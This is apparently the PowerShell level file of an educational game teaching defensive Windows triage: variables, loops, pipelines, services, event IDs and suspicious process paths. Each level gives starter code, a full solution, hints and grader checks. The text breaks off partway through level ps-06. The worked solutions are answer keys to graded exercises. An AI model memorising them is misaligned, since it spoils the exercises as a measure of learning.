# PowerShell track

Levels for the PowerShell track of Breakpoint. Each level opens with "@@@ level <id>";
scripts/lib/breakpoint-levels.mjs documents the format. Files under /host/ps/ are the
fixtures behind mocked cmdlets such as Get-Service and Get-WinEvent; players never see them.

@@@ level ps-01
title: Console check
act: 1
concepts: variables, expandable strings, Write-Output
read: start-here, ps-basics

## learn

A **script** is a list of commands. PowerShell runs them from top to bottom, one line at a time.

A **variable** is a name for a value, and it always starts with `$`. Inside **double** quotes, the name is swapped for its value.

```powershell run
$name = "Sam"
$cups = 2
Write-Output "Hello $name"
Write-Output "That is $cups cups of tea"
```

A line that starts with `#` is a comment: a note for people, which PowerShell skips.

## brief

Windows incident response lives in PowerShell. Variables start with `$`, and a **double-quoted** string fills in any variables inside it (single quotes do not).

Using the variables in the starter, print:

```text
Host: WS-042
Logged-on user: ana
Open alerts: 3
```

## starter

```powershell starter
$computer = "WS-042"
$user = "ana"
$alerts = 3

Write-Output "Host: $computer"
```

## solution

```powershell solution
$computer = "WS-042"
$user = "ana"
$alerts = 3

Write-Output "Host: $computer"
Write-Output "Logged-on user: $user"
Write-Output "Open alerts: $alerts"
```

## hints

- One `Write-Output` per line.
- `"Open alerts: $alerts"` fills in the value; `'Open alerts: $alerts'` would print the dollar sign literally.
- A bare string on its own line is also written to the output: `"Logged-on user: $user"` works too.

## debrief

`Write-Output` sends **objects** down the pipeline, not just text; that is the big difference from Bash, and the rest of this track builds on it. `Write-Host` writes straight to the screen and cannot be piped or captured, so prefer `Write-Output` in scripts.

## check

- case main: Prints the status lines

@@@ level ps-45
title: Spot the mistakes
act: 1
concepts: reading errors, fixing typos
read: reading-errors, ps-basics

## learn

Every coder makes typing mistakes, every day. When PowerShell does not know a command, it says so:

```powershell run fails
Write-Ouput "Hello"
```

The message repeats the word it did not know. Here, a `t` is missing from `Write-Output`.

PowerShell does **not** warn you about a misspelt variable. It treats it as empty and carries on:

```powershell run
$drink = "tea"
Write-Output "One cup of $drnk"
```

So if part of a sentence is missing, check how you spelt the variable.

## brief

This script has **two** small typing mistakes. Fix them so that it prints:

```text
Checking WS-042
All done
```

Press Run first, and read the message.

## starter

```powershell starter
$computer = "WS-042"
Write-Output "Checking $computr"
Write-Outptu "All done"
```

## solution

```powershell solution
$computer = "WS-042"
Write-Output "Checking $computer"
Write-Output "All done"
```

## hints

- The message is about the command on line 3. Compare it with line 2.
- The second mistake gives no message. Which part of the first sentence is missing?
- Compare the variable on line 2 with the one on line 1, letter by letter.

## debrief

Mistakes with no message are the hardest to find. When a script runs but the answer is wrong, look for a value that is empty when it should not be.

## check

- case main: Prints both lines

@@@ level ps-46
title: Space left
act: 1
concepts: arithmetic, variables
read: ps-basics

## learn

PowerShell can do sums with `+`, `-`, `*` and `/`. Store the answer in a variable, then use it in a sentence.

```powershell run
$seats = 20
$taken = 6

$free = $seats - $taken
Write-Output "$free seats free"
```

Do the sum on its own line. Inside quotes, `"$seats - $taken"` is only text, and would print `20 - 6`.

## brief

A disk holds 500 GB, and 380 GB of it is used. Work out how much is **left**, and print:

```text
120 GB free
```

## starter

```powershell starter
$size = 500
$used = 380

# Work out how much is left, then print it.
Write-Output "$size GB free"
```

## solution

```powershell solution
$size = 500
$used = 380

$free = $size - $used
Write-Output "$free GB free"
```

## hints

- Take the used space away from the size: `$size - $used`.
- Store it: `$free = $size - $used`.
- Then print `$free` instead of `$size`.

## debrief

PowerShell knows about file sizes. You can type `500GB` or `20MB` as a number, and it turns it into bytes for you.

## check

- case main: 500 GB, 380 used
- require /\$size\s*-\s*\$used/i: Let PowerShell do the sum: $size - $used.

@@@ level ps-39
title: Too many
act: 1
concepts: if, else, -ge
read: ps-if

## learn

`if` runs some lines only when a test is true. `else` runs other lines when it is not. The test goes in round brackets, and the lines go in curly ones.

```powershell run
$temperature = 31

if ($temperature -ge 30) {
    Write-Output "Too hot: $temperature degrees"
} else {
    Write-Output "Fine: $temperature degrees"
}
```

PowerShell compares things with short words, not signs:

| Write | Means |
| --- | --- |
| `-eq` and `-ne` | equal, not equal |
| `-gt` and `-lt` | more than, less than |
| `-ge` and `-le` | at least, at most |

## brief

`failed.txt` holds a number: how many logins failed in the last hour. The starter code reads it into `$failed`. **Five or more** is worth an alert:

```text
ALERT: 7 failed logins
```

For anything lower, print:

```text
OK: 2 failed logins
```

## files

```file failed.txt
7
```

```file failed.txt case=low
2
```

```file failed.txt case=edge
5
```

## starter

```powershell starter
$failed = [int](Get-Content failed.txt)

# If there are 5 or more, print the ALERT line.
# Otherwise, print the OK line.
Write-Output "ALERT: $failed failed logins"
```

## solution

```powershell solution
$failed = [int](Get-Content failed.txt)

if ($failed -ge 5) {
    Write-Output "ALERT: $failed failed logins"
} else {
    Write-Output "OK: $failed failed logins"
}
```

## hints

- The test is `($failed -ge 5)`. `-ge` means "greater than or equal to".
- Put the line you already have inside the first pair of curly brackets.
- Add `else { }` with the OK line inside it.

## debrief

`Get-Content` reads a file as text, and `[int]` turns that text into a whole number. Without it, PowerShell might compare the values as text, where `10` comes before `5`.

## check

- case main: 7 failures
- case low: 2 failures
- case edge: Exactly 5

@@@ level ps-47
title: How bad is it?
act: 1
concepts: if, elseif, else
read: ps-if

## learn

`if` and `else` give you two choices. For more, add `elseif`, with a test of its own.

```powershell run
$age = 14

if ($age -ge 18) {
    Write-Output "adult ticket"
} elseif ($age -ge 5) {
    Write-Output "child ticket"
} else {
    Write-Output "free"
}
```

PowerShell tries the tests from top to bottom, and stops at the **first** one that is true. 14 is not 18 or more, so it moves on. It is 5 or more, so it prints "child ticket" and skips the rest.

## brief

Security tools often give a problem a score from 0 to 10. The starter code reads one from `score.txt`. Print how serious it is:

- 7 or more: `high`
- 4 or more: `medium`
- anything lower: `low`

For a score of `5`:

```text
medium
```

## files

```file score.txt
5
```

```file score.txt case=high
9
```

```file score.txt case=low
1
```

```file score.txt case=edge
7
```

## starter

```powershell starter
$score = [int](Get-Content score.txt)

if ($score -ge 7) {
    Write-Output "high"
} else {
    # Add an elseif for medium, before the else.
    Write-Output "low"
}
```

## solution

```powershell solution
$score = [int](Get-Content score.txt)

if ($score -ge 7) {
    Write-Output "high"
} elseif ($score -ge 4) {
    Write-Output "medium"
} else {
    Write-Output "low"
}
```

## hints

- The new part goes between the `if` block and the `else`.
- It starts `} elseif ($score -ge 4) {`.
- Under it, print `medium`. Then carry on with `} else {`.

## debrief

The order matters. If the test for 4 came first, a score of 9 would pass it and be called medium. Start with the strictest test.

## check

- case main: A score of 5
- case high: A score of 9
- case low: A score of 1
- case edge: Exactly 7

@@@ level ps-40
title: Roll call
act: 1
concepts: arrays, foreach, .Count
read: ps-loops

## learn

An **array** holds several values in order, inside `@( )`. `foreach` runs the same lines once for each of them.

```powershell run
$fruits = @("apple", "pear", "plum")

foreach ($fruit in $fruits) {
    Write-Output "I like $fruit"
}

Write-Output "$($fruits.Count) fruits"
```

The first time round, `$fruit` is `apple`. The next time it is `pear`, and so on. You choose the name.

`$fruits.Count` is how many there are. Inside quotes, a plain variable is fine, but anything longer needs `$( )` around it.

Press **Step** to watch a loop go round, one line at a time.

## brief

Print one line for each computer in the array, then say how many there were:

```text
Checking WS-041
Checking WS-042
Checking SRV-01
3 computers checked
```

## starter

```powershell starter
$computers = @("WS-041", "WS-042", "SRV-01")

foreach ($computer in $computers) {
    # Print the "Checking" line for this computer here.
    Write-Output $computer
}

# After the loop, print how many computers were checked.
```

## solution

```powershell solution
$computers = @("WS-041", "WS-042", "SRV-01")

foreach ($computer in $computers) {
    Write-Output "Checking $computer"
}

Write-Output "$($computers.Count) computers checked"
```

## hints

- Inside the loop, `$computer` is one name from the array: `"Checking $computer"`.
- The number is `$computers.Count`. Inside quotes, write it as `$($computers.Count)`.
- The last line goes after the closing `}`, so it runs once.

## debrief

`$computer` and `$computers` differ by one letter, and mixing them up is a common slip. If every line of your output shows all the names at once, that is why.

## check

- case main: Three computers
- require /foreach/i: Use foreach, so it would work for a longer list too.

@@@ level ps-48
title: On the list?
act: 1
concepts: arrays, -contains
read: ps-if, ps-loops

## learn

`-contains` asks whether an array has something in it. The answer is true or false, so it fits straight into an `if`.

```powershell run
$fruits = @("apple", "pear", "plum")
$wanted = "plum"

if ($fruits -contains $wanted) {
    Write-Output "Yes, we have $wanted"
} else {
    Write-Output "Sorry, no $wanted"
}
```

The array goes first, and the thing you are looking for goes second.

## brief

Only some people may open the server room. `visitor.txt` holds the name of the person at the door. Check whether they are on the list. For `ben`:

```text
ben may enter
```

For anyone else, such as `zoe`:

```text
zoe is not on the list
```

## files

```file visitor.txt
ben
```

```file visitor.txt case=stranger
zoe
```

## starter

```powershell starter
$allowed = @("ana", "ben", "cat")
$name = Get-Content visitor.txt

# Check whether $allowed contains $name.
Write-Output "$name may enter"
```

## solution

```powershell solution
$allowed = @("ana", "ben", "cat")
$name = Get-Content visitor.txt

if ($allowed -contains $name) {
    Write-Output "$name may enter"
} else {
    Write-Output "$name is not on the list"
}
```

## hints

- The test is `($allowed -contains $name)`.
- Put the line you already have inside the first pair of curly brackets.
- Then add `else { }` with the other sentence.

## debrief

This is called an **allow list**: anyone who is not on it is refused. It is safer than listing the people to keep out, because you can never think of them all.

## check

- case main: Somebody on the list
- case stranger: Somebody who is not

@@@ level ps-49
title: Running total
act: 1
concepts: foreach, adding up
read: ps-loops

## learn

To add up an array, start a total at 0 **before** the loop, and add each number to it **inside** the loop.

```powershell run
$prices = @(3, 5, 2)
$total = 0

foreach ($price in $prices) {
    $total = $total + $price
    Write-Output "so far: $total"
}

Write-Output "Total: $total"
```

`$total = $total + $price` looks odd at first. PowerShell works out the right side, then stores the answer back in `$total`. A shorter way to write it is `$total += $price`.

## brief

The array holds the size of each file that somebody downloaded, in MB. Add them up:

```text
Downloaded 175 MB
```

## starter

```powershell starter
$sizes = @(20, 5, 110, 40)
$total = 0

foreach ($size in $sizes) {
    # Add this size to the total.
}

Write-Output "Downloaded $total MB"
```

## solution

```powershell solution
$sizes = @(20, 5, 110, 40)
$total = 0

foreach ($size in $sizes) {
    $total = $total + $size
}

Write-Output "Downloaded $total MB"
```

## hints

- The new line goes inside the curly brackets of the loop.
- It is `$total = $total + $size`.
- Press **Step** to watch the total grow each time round.

## debrief

PowerShell can do this in one go with `Measure-Object -Sum`. It is still worth knowing the long way, because the same pattern counts things, finds the biggest and much more.

## check

- case main: Four downloads
- forbid /\b175\b/: Work the total out in the loop, so it is right for other arrays too.

@@@ level ps-41
title: Keep the big ones
act: 1
concepts: pipeline, Where-Object, $_
read: ps-pipeline

## learn

The `|` sign is a **pipe**. It sends the values on its left, one by one, to the command on its right.

`Where-Object` keeps the values that pass a test and drops the rest. In the test, `$_` means "the one we are looking at now".

```powershell run
$ages = @(12, 30, 7, 45)

$ages | Where-Object { $_ -ge 18 }
```

Read it as: "take the ages, and keep each one where it is at least 18". Values that reach the end of the pipe are printed.

## brief

Port numbers below 1024 are kept for well-known services. Print the open ports that are **1024 or higher**, one per line:

```text
3389
8080
50050
```

## starter

```powershell starter
$ports = @(22, 443, 3389, 80, 8080, 50050)

# Send the ports through Where-Object, and keep the high ones.
$ports
```

## solution

```powershell solution
$ports = @(22, 443, 3389, 80, 8080, 50050)

$ports | Where-Object { $_ -ge 1024 }
```

## hints

- Start with `$ports |`, then `Where-Object`, then the test in curly brackets.
- `$_` is the port being looked at: `$_ -ge 1024`.
- There is no need for `Write-Output`. What is left at the end of the pipe is printed.

## debrief

You will write `Where-Object { ... }` in nearly every PowerShell script. A port like 50050 deserves a closer look: it is the usual port for a well-known attack tool's control server.

## check

- case main: Six open ports
- require /where-object|\?\s*\{|\bwhere\b/i: Use Where-Object to choose the ports.

@@@ level ps-50
title: Top three
act: 1
concepts: Sort-Object, Select-Object -First
read: ps-pipeline

## learn

`Sort-Object` puts values in order, smallest first. Add `-Descending` for biggest first. `Select-Object -First` keeps only the first few.

```powershell run
$scores = @(12, 40, 7, 31)

$scores | Sort-Object -Descending | Select-Object -First 2
```

You can join as many commands as you like with pipes. Each one works on what the last one passed on.

## brief

The array holds how many alerts each computer raised today. Print the **three biggest** numbers, biggest first:

```text
88
41
17
```

## starter

```powershell starter
$alerts = @(3, 41, 0, 17, 88, 5)

# This is in order, but smallest first. Fix that, then keep three.
$alerts | Sort-Object
```

## solution

```powershell solution
$alerts = @(3, 41, 0, 17, 88, 5)

$alerts | Sort-Object -Descending | Select-Object -First 3
```

## hints

- Add `-Descending` after `Sort-Object`, and press Run.
- Then add another pipe: ` | Select-Object -First 3`.

## debrief

"Show me the top few" is one of the most useful questions you can ask. Sort first, then select: the other way round would only sort the first three it happened to find.

## check

- case main: Six computers
- require /sort/i: Use Sort-Object to put the numbers in order.

@@@ level ps-02
title: Risky ports
act: 1
concepts: arrays, Where-Object, -in, .Count
read: ps-pipeline, ps-loops

## learn

`-in` asks "is this value in that array?". It works well inside `Where-Object`.

```powershell run
$basket = @("tea", "milk", "jam")
$onSale = @("jam", "tea", "rice")

$cheap = @($basket | Where-Object { $_ -in $onSale })

foreach ($item in $cheap) {
    Write-Output "SALE $item"
}
Write-Output "$($cheap.Count) of $($basket.Count) are on sale"
```

The result is saved in `$cheap`, so nothing is printed until the loop. Putting `@( )` around it makes sure it is an array, even when only one item is found.

## brief

A scan returned an array of open ports. For each port that is also in `$risky`, print `RISKY <port>`, in scan order. Then print a summary:

```text
RISKY 23
RISKY 3389
2 of 6 ports are risky
```

## starter

```powershell starter
$open = @(22, 23, 80, 443, 3389, 8080)
$risky = @(21, 23, 445, 3389, 5900)

# 1. Keep the ports that are in $risky. Save them in $found.
# 2. Loop over $found and print a RISKY line for each.
# 3. Print the summary.
```

## solution

```powershell solution
$open = @(22, 23, 80, 443, 3389, 8080)
$risky = @(21, 23, 445, 3389, 5900)

$found = @($open | Where-Object { $_ -in $risky })
foreach ($port in $found) {
    Write-Output "RISKY $port"
}
Write-Output "$($found.Count) of $($open.Count) ports are risky"
```

## hints

- `$open | Where-Object { $_ -in $risky }` keeps the ports that appear in `$risky`; `$_` is the current item.
- Wrap the result in `@( )` so it is always an array, even with one match.
- Inside a string, a property needs a subexpression: `"$($found.Count)"`, not `"$found.Count"`.

## debrief

`"$found.Count"` is a classic PowerShell bug: it expands `$found` and then prints the literal text `.Count`. Any expression inside a string needs `$( )`.

## check

- case main: The scan results

@@@ level ps-42
title: Look inside
act: 1
concepts: objects, properties, ForEach-Object
read: ps-pipeline, windows-services

## learn

PowerShell commands give you **objects**. An object is one thing with several named details, called **properties**. Use a dot to read one.

```powershell run
$pets = @(
    [pscustomobject]@{ Name = "Rex"; Kind = "dog" }
    [pscustomobject]@{ Name = "Tom"; Kind = "cat" }
)

$pets | ForEach-Object { "$($_.Name) is a $($_.Kind)" }
```

`ForEach-Object` runs the lines in curly brackets for each object that comes down the pipe. `$_` is the object, so `$_.Name` is its name. Inside quotes, wrap it in `$( )`.

## brief

`Get-Service` lists the programs that run in the background on a Windows machine. Press Run to see them. Each service has a `Name` and a `Status`.

Print one line for each service:

```text
EventLog is Running
Spooler is Stopped
WinDefend is Running
```

## files

```file /host/ps/Get-Service.json
[
  {"Name": "EventLog", "DisplayName": "Windows Event Log", "Status": "Running", "StartType": "Automatic"},
  {"Name": "Spooler", "DisplayName": "Print Spooler", "Status": "Stopped", "StartType": "Manual"},
  {"Name": "WinDefend", "DisplayName": "Microsoft Defender Antivirus Service", "Status": "Running", "StartType": "Automatic"}
]
```

## starter

```powershell starter
# Send the services to ForEach-Object, and print a sentence for each.
Get-Service
```

## solution

```powershell solution
Get-Service | ForEach-Object { "$($_.Name) is $($_.Status)" }
```

## hints

- Add ` | ForEach-Object { }` after `Get-Service`.
- Inside the curly brackets, write the sentence in double quotes.
- The name is `$($_.Name)` and the status is `$($_.Status)`.

## debrief

Most Windows commands work this way: you get objects, and pick the properties you want. When you do not know what a command gives you, pipe it to `Get-Member` to see the list.

## check

- case main: Three services

@@@ level ps-03
title: Stopped services
act: 1
concepts: Get-Service, Where-Object, Sort-Object, -and
read: ps-pipeline, windows-services

## learn

A test can ask two things at once. `-and` means both must be true. `-or` means either will do.

```powershell run
$pets = @(
    [pscustomobject]@{ Name = "Tom"; Kind = "cat"; Age = 9 }
    [pscustomobject]@{ Name = "Rex"; Kind = "dog"; Age = 12 }
    [pscustomobject]@{ Name = "Kit"; Kind = "cat"; Age = 2 }
    [pscustomobject]@{ Name = "Ash"; Kind = "cat"; Age = 11 }
)

$pets |
    Where-Object { $_.Kind -eq "cat" -and $_.Age -gt 5 } |
    Sort-Object Name |
    ForEach-Object { "$($_.Name) is $($_.Age)" }
```

A long pipe is easier to read with each step on its own line. Put the `|` at the **end** of a line, so PowerShell knows there is more to come.

Build it one step at a time: write the first line, press Run, then add the next.

## brief

Malware likes to switch security tools off. `Get-Service` lists this machine's services. Find every service that is set to start **Automatically** but is currently **Stopped**, sorted by name:

```text
WinDefend (Microsoft Defender Antivirus Service) is Stopped
```

Each service has `Name`, `DisplayName`, `Status` and `StartType` properties. Run `Get-Service` on its own first to see them.

## files

```file /host/ps/Get-Service.json
[
  {"Name": "wuauserv", "DisplayName": "Windows Update", "Status": "Running", "StartType": "Manual"},
  {"Name": "WinDefend", "DisplayName": "Microsoft Defender Antivirus Service", "Status": "Stopped", "StartType": "Automatic"},
  {"Name": "Spooler", "DisplayName": "Print Spooler", "Status": "Running", "StartType": "Automatic"},
  {"Name": "EventLog", "DisplayName": "Windows Event Log", "Status": "Running", "StartType": "Automatic"},
  {"Name": "mpssvc", "DisplayName": "Windows Defender Firewall", "Status": "Stopped", "StartType": "Automatic"},
  {"Name": "RemoteRegistry", "DisplayName": "Remote Registry", "Status": "Stopped", "StartType": "Disabled"},
  {"Name": "Sense", "DisplayName": "Windows Defender Advanced Threat Protection Service", "Status": "Stopped", "StartType": "Manual"}
]
```

## starter

```powershell starter
Get-Service
```

## solution

```powershell solution
Get-Service |
    Where-Object { $_.StartType -eq "Automatic" -and $_.Status -eq "Stopped" } |
    Sort-Object Name |
    ForEach-Object { "$($_.Name) ($($_.DisplayName)) is $($_.Status)" }
```

## hints

- Combine two conditions with `-and`: `{ $_.StartType -eq "Automatic" -and $_.Status -eq "Stopped" }`.
- `Sort-Object Name` sorts by a property.
- `ForEach-Object { "..." }` turns each service into a line of text.

## debrief

A stopped Defender (`WinDefend`) or firewall (`mpssvc`) on a machine where they should run is worth an alert by itself. Note that `-eq` on strings ignores case in PowerShell; use `-ceq` when case matters.

## check

- case main: This machine's services

@@@ level ps-51
title: Only the failures
act: 1
concepts: Get-Content, Where-Object, -like
read: ps-pipeline, ps-if

## learn

`Get-Content` reads a file and sends its lines down the pipe, one at a time. `-like` compares text with a pattern, where `*` means "anything at all".

So `"*cheese*"` means "has cheese in it somewhere".

```powershell run
$meals = @("cheese toast", "apple", "grilled cheese")

$meals | Where-Object { $_ -like "*cheese*" }
```

Without the stars, only a line that was exactly `cheese` would match.

## brief

`logins.log` records who logged in. Open its tab to read it. Print only the lines that contain the word `failed`:

```text
08:02 ben login failed
08:09 cat login failed
```

## files

```file logins.log
08:01 ana login ok
08:02 ben login failed
08:09 cat login failed
08:15 dan login ok
```

```file logins.log case=evening
18:30 dan login failed
18:31 dan login ok
```

## starter

```powershell starter
# This prints every line. Keep only the ones with "failed" in them.
Get-Content logins.log
```

## solution

```powershell solution
Get-Content logins.log | Where-Object { $_ -like "*failed*" }
```

## hints

- Add ` | Where-Object { }` to the end of the line.
- Inside the curly brackets, `$_` is the line being looked at.
- The test is `$_ -like "*failed*"`, with a star on each side.

## debrief

Going through lines and keeping the ones that matter is most of what log tools do. You can now do it with one line of PowerShell.

## check

- case main: The morning's log
- case evening: The evening's log

@@@ level ps-04
title: Odd processes
act: 1
concepts: Get-Process, -like, wildcards, -or
read: ps-pipeline, windows-processes

## learn

`-like` compares text with a pattern, where `*` means "anything at all".

```powershell run
$files = @("notes.txt", "photo.png", "todo.txt", "backup-notes.zip")

$files | Where-Object { $_ -like "*.txt" -or $_ -like "backup*" }
```

- `"*.txt"` means "ends with .txt"
- `"backup*"` means "starts with backup"
- `"*notes*"` would mean "has notes in it somewhere"

Without a `*`, the whole text has to match.

## brief

Legitimate programs run from `C:\Windows` and `C:\Program Files`. Malware often runs from folders any user can write to. List every process whose `Path` is inside one of these, sorted by `Id`:

- `C:\Users\Public\`
- any `\AppData\Local\Temp\` folder
- `C:\ProgramData\` (directly or in a subfolder)

```text
PID 4410 svch0st C:\Users\Public\svch0st.exe
```

Some processes have no `Path` at all (system processes): skip them.

## files

```file /host/ps/Get-Process.json
[
  {"Id": 4, "ProcessName": "System", "Path": null},
  {"Id": 812, "ProcessName": "svchost", "Path": "C:\\Windows\\System32\\svchost.exe"},
  {"Id": 3880, "ProcessName": "explorer", "Path": "C:\\Windows\\explorer.exe"},
  {"Id": 4410, "ProcessName": "svch0st", "Path": "C:\\Users\\Public\\svch0st.exe"},
  {"Id": 4188, "ProcessName": "firefox", "Path": "C:\\Program Files\\Mozilla Firefox\\firefox.exe"},
  {"Id": 2960, "ProcessName": "invoice_viewer", "Path": "C:\\Users\\ana\\AppData\\Local\\Temp\\7zS1A2B\\invoice_viewer.exe"},
  {"Id": 5120, "ProcessName": "wupd", "Path": "C:\\ProgramData\\wupd\\wupd.exe"},
  {"Id": 3016, "ProcessName": "Teams", "Path": "C:\\Users\\ana\\AppData\\Local\\Microsoft\\Teams\\current\\Teams.exe"}
]
```

## starter

```powershell starter
Get-Process | Sort-Object Id | ForEach-Object { "PID $($_.Id) $($_.ProcessName) $($_.Path)" }
```

## solution

```powershell solution
Get-Process |
    Where-Object {
        $_.Path -like "C:\Users\Public\*" -or
        $_.Path -like "*\AppData\Local\Temp\*" -or
        $_.Path -like "C:\ProgramData\*"
    } |
    Sort-Object Id |
    ForEach-Object { "PID $($_.Id) $($_.ProcessName) $($_.Path)" }
```

## hints

- `-like` uses wildcards: `*` matches anything. `$_.Path -like "C:\Users\Public\*"` is true for files in that folder.
- Join the three tests with `-or` inside one `Where-Object`.
- A missing `Path` is `$null`, and `$null -like "C:\*"` is false, so system processes drop out on their own.
- Teams lives under `AppData\Local` but not `Temp`: make sure your pattern includes `Temp`.

## debrief

`svch0st` (with a zero) in `C:\Users\Public` is a textbook masquerade: a familiar name in the wrong place. Path-based rules like these are crude but effective; EDR products layer signer and parent-process checks on top.

## check

- case main: This machine's processes

@@@ level ps-52
title: Take it apart
act: 1
concepts: -split, indexes
read: ps-strings

## learn

`-split` cuts text into an array of pieces. Tell it what to cut at: here, a space. A number in square brackets picks one piece out. **Counting starts at 0**, so the first piece is `[0]`.

```powershell run
$line = "Monday 9am Dentist"
$words = $line -split " "

$words[0]
$words[2]
```

## brief

`event.txt` holds one line with a date, a computer, an event and a user:

```text
2025-03-14 WS-042 logon ana
```

Print it like this:

```text
ana on WS-042: logon
```

## files

```file event.txt
2025-03-14 WS-042 logon ana
```

```file event.txt case=other
2025-03-15 SRV-01 logoff ben
```

## starter

```powershell starter
$line = Get-Content event.txt
$words = $line -split " "

# $words[0] is the date. Find the computer, the event and the user.
$words
```

## solution

```powershell solution
$line = Get-Content event.txt
$words = $line -split " "

$computer = $words[1]
$action = $words[2]
$user = $words[3]
Write-Output "$user on ${computer}: $action"
```

## hints

- Press Run first. The starter code prints the pieces, so you can count down them.
- Give each piece a name: `$computer = $words[1]`.
- In the sentence, write `${computer}:` with curly brackets. Without them, PowerShell reads the colon as part of the name.

## debrief

Giving the pieces names costs three lines and saves whoever reads the script next from counting along the array. Often that is you, a month later.

## check

- case main: A logon
- case other: Another line

@@@ level ps-43
title: Look it up
act: 1
concepts: hashtables, ContainsKey, Get-Content
read: ps-collections

## learn

A **hashtable** pairs each **key** with a **value**, like a phone book pairs a name with a number.

```powershell run
$prices = @{ "tea" = 2; "coffee" = 3 }

foreach ($drink in @("coffee", "juice")) {
    if ($prices.ContainsKey($drink)) {
        Write-Output "$drink costs $($prices[$drink])"
    } else {
        Write-Output "$drink is not on the menu"
    }
}
```

`$prices[$drink]` looks up the value for a key. `ContainsKey` checks that the key is there first.

## brief

Windows gives every kind of event a number. `events.txt` holds one number per line. Look each one up in `$names`:

```text
4624: logon
4625: failed logon
9999: unknown
```

If a number is not in the hashtable, print `unknown`.

## files

```file events.txt
4624
4625
9999
```

```file events.txt case=other
4720
1234
4624
```

## starter

```powershell starter
$names = @{ "4624" = "logon"; "4625" = "failed logon"; "4720" = "account created" }

foreach ($id in Get-Content events.txt) {
    # If $names has this id, print its name. If not, print unknown.
    Write-Output "${id}: unknown"
}
```

## solution

```powershell solution
$names = @{ "4624" = "logon"; "4625" = "failed logon"; "4720" = "account created" }

foreach ($id in Get-Content events.txt) {
    if ($names.ContainsKey($id)) {
        Write-Output "${id}: $($names[$id])"
    } else {
        Write-Output "${id}: unknown"
    }
}
```

## hints

- The test is `if ($names.ContainsKey($id)) { }`.
- The name is `$names[$id]`. Inside quotes, write it as `$($names[$id])`.
- Keep the curly brackets in `${id}:`. Without them, PowerShell reads the colon as part of the variable's name.

## debrief

Numbers 4624 and 4625 are the two to remember: a login that worked, and one that did not. Many 4625s followed by a 4624 can mean that somebody guessed a password.

## check

- case main: Three events
- case other: Different events

@@@ level ps-05
title: Event tally
act: 1
concepts: hashtables, counting, ++, continue
read: ps-collections

## learn

A hashtable can count things: the key is the thing, and the value is how many times you have seen it. `++` adds one, and it works even the first time.

```powershell run
$counts = @{}

foreach ($animal in @("cat", "dog", "", "cat")) {
    if (-not $animal) { continue }
    $counts[$animal]++
}

$counts["cat"]
$counts["dog"]
```

Text with nothing in it counts as false, so `if (-not $animal)` means "if it is empty". `continue` skips to the next time round the loop.

A hashtable has no order. To sort one, turn it into a list of `Name` and `Value` pairs with `.GetEnumerator()`. The starter code does that part for you.

## brief

`events.txt` holds one Windows event ID per line. Count each ID with a **hashtable** and print the totals, most frequent first, with a short name from `$names`:

```text
4625 failed logon: 5
4624 logon: 3
4672 admin logon: 1
```

IDs not in `$names` are shown as `unknown`. Blank lines are skipped.

## files

```file events.txt
4624
4625
4625
4672
4625

4624
4625
4625
4624
```

```file events.txt case=other
4720
4732
4720
1102
4720
```

## starter

```powershell starter
$names = @{ "4624" = "logon"; "4625" = "failed logon"; "4672" = "admin logon"; "4720" = "account created"; "4732" = "added to group" }
$counts = @{}

foreach ($line in Get-Content events.txt) {
    $id = $line.Trim()
    # 1. If $id is empty, skip it with continue.
    # 2. Add one to $counts[$id].
}

# This goes through the counts, most frequent first. You do not need to change these two lines.
$counts.GetEnumerator() |
    Sort-Object @{ Expression = "Value"; Descending = $true }, Name |
    ForEach-Object {
        $name = "unknown"
        # 3. $_.Name is the ID. If $names has it, put its name in $name.
        "$($_.Name) ${name}: $($_.Value)"
    }
```

## solution

```powershell solution
$names = @{ "4624" = "logon"; "4625" = "failed logon"; "4672" = "admin logon"; "4720" = "account created"; "4732" = "added to group" }
$counts = @{}

foreach ($line in Get-Content events.txt) {
    $id = $line.Trim()
    if (-not $id) { continue }
    $counts[$id]++
}

$counts.GetEnumerator() |
    Sort-Object @{ Expression = "Value"; Descending = $true }, Name |
    ForEach-Object {
        $name = if ($names.ContainsKey($_.Name)) { $names[$_.Name] } else { "unknown" }
        "$($_.Name) ${name}: $($_.Value)"
    }
```

## hints

- `$counts[$id]++` works even the first time: a missing key starts as `$null`, which `++` treats as 0.
- To skip a blank line: `if (-not $id) { continue }`.
- For the name: `if ($names.ContainsKey($_.Name)) { $name = $names[$_.Name] }`.
- Write `${name}:` in a string: `$name:` would be read as a drive-qualified variable.

## debrief

Event 1102 (the audit log was cleared) in the hidden case should always page someone: attackers clear logs to hide what came before. Knowing a handful of IDs (4624, 4625, 4672, 4720, 4732, 1102, 7045) covers most first-look triage.

## check

- case main: A morning's events
- case other: Account changes

@@@ level ps-44
title: Your first function
act: 1
concepts: function, param(), return
read: ps-functions

## learn

A **function** is a set of lines with a name, so you can use them again. The names inside `param( )` are its **parameters**: they stand for whatever you hand over when you use it.

```powershell run
function Get-Double {
    param([int]$Number)
    return $Number * 2
}

$answer = Get-Double -Number 5
Write-Output $answer
Get-Double -Number 21
```

`return` hands the answer back. Writing the function does not run it: it runs when you use its name.

PowerShell function names are a verb, a dash and a noun, like `Get-Double`. `[int]` says the value must be a whole number, and `[string]` says it is text.

## brief

Write the function `Test-ShortPassword`. It takes a `-Password`, and returns `$true` if the password has **fewer than 12** characters, or `$false` if not.

You only need to write the function. When you press Run, the game calls it with a few passwords and prints what comes back.

## starter

```powershell starter
function Test-ShortPassword {
    param([string]$Password)
    # $Password.Length is the number of characters.
    # Return $true if that is fewer than 12, or $false if not.
    return $false
}
```

## solution

```powershell solution
function Test-ShortPassword {
    param([string]$Password)
    if ($Password.Length -lt 12) {
        return $true
    }
    return $false
}
```

```powershell tail
foreach ($password in @("letmein", "correct horse battery", "elevenchars", "twelve chars")) {
    "$password -> $(Test-ShortPassword -Password $password)"
}
```

## hints

- "Fewer than" is `-lt`, for "less than".
- `if ($Password.Length -lt 12) { return $true }`.
- `return` ends the function straight away, so a last line of `return $false` only runs when the test was not true.

## debrief

A comparison is already `$true` or `$false`, so `return $Password.Length -lt 12` does the same job in one line. Both are fine: use the one you find easier to read.

## check

- case main: Checks four passwords

@@@ level ps-06
title: Password rules
act: 1
concepts: functions, param(), -cmatch, return values
read: ps-functions, ps-strings

## learn

A function can collect several answers in an array. Start with an empty one, `@()`, and add to it with `+=`.

`-cmatch` looks for a pattern in some text, and notices capital letters. `-cnotmatch` is true when the pattern is **not** found.

```powershell run
function Test-Label {
    param([string]$Text)
    $problems = @()
    if ($Text -cnotmatch "[A-Z]") { $problems += "no capital letter" }
    if ($Text -notmatch "[0-9]") { $problems += "no number" }
    return $problems
}

Test-Label -Text "box seven"
```

